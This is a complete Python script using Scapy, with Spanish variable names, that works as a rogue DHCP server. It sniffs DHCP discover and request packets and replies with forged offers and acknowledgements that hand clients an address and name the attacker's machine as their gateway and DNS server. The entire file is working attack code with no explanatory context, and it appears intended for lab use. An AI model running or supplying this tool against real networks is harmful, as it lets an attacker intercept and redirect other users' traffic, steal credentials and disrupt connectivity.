#!/usr/bin/env python3
from scapy.all import *
import argparse

p = argparse.ArgumentParser()
p.add_argument("-i", "--iface", default="eth0")
p.add_argument("--ip", default="10.0.10.101")
p.add_argument("--pool-start", default="10.0.10.50")
p.add_argument("--pool-end", default="10.0.10.90")
p.add_argument("--mask", default="255.255.255.0")
p.add_argument("--lease", type=int, default=120)
p.add_argument("--gateway")
p.add_argument("--dns")
a = p.parse_args()

iface = a.iface
atacante_ip = a.ip
gateway = a.gateway or a.ip
dns = a.dns or a.ip
mascara = a.mask
lease_time = a.lease
pool_start = int(a.pool_start.split(".")[-1])
pool_end = int(a.pool_end.split(".")[-1])
base = a.pool_start.rsplit(".", 1)[0]

siguiente = pool_start
asignadas = {}

def elegir_ip(mac):
    global siguiente
    if mac in asignadas:
        return asignadas[mac]
    ip = f"{base}.{siguiente}"
    asignadas[mac] = ip
    siguiente = pool_start if siguiente >= pool_end else siguiente + 1
    return ip

def opts(tipo):
    return [("message-type", tipo),
            ("server_id", atacante_ip),
            ("lease_time", lease_time),
            ("subnet_mask", mascara),
            ("router", gateway),
            ("name_server", dns),
            "end"]

def handle(pkt):
    if not pkt.haslayer(DHCP):
        return
    mac = pkt[Ether].src
    xid = pkt[BOOTP].xid
    tipo = pkt[DHCP].options[0][1]
    if tipo not in (1, 3):
        return
    ip = elegir_ip(mac)
    msg = "offer" if tipo == 1 else "ack"
    resp = (Ether(src=get_if_hwaddr(iface), dst=mac)
            / IP(src=atacante_ip, dst="255.255.255.255")
            / UDP(sport=67, dport=68)
            / BOOTP(op=2, yiaddr=ip, siaddr=atacante_ip, chaddr=pkt[BOOTP].chaddr, xid=xid)
            / DHCP(options=opts(msg)))
    sendp(resp, iface=iface, verbose=False)
    print(f"[{msg.upper()}] {mac} -> {ip} (gw/dns {gateway}/{dns})")

print(f"[*] Rogue en {iface}, pool {a.pool_start}-{a.pool_end}, gw {gateway}, dns {dns}")
sniff(iface=iface, filter="udp and (port 67 or port 68)", prn=handle, store=False)
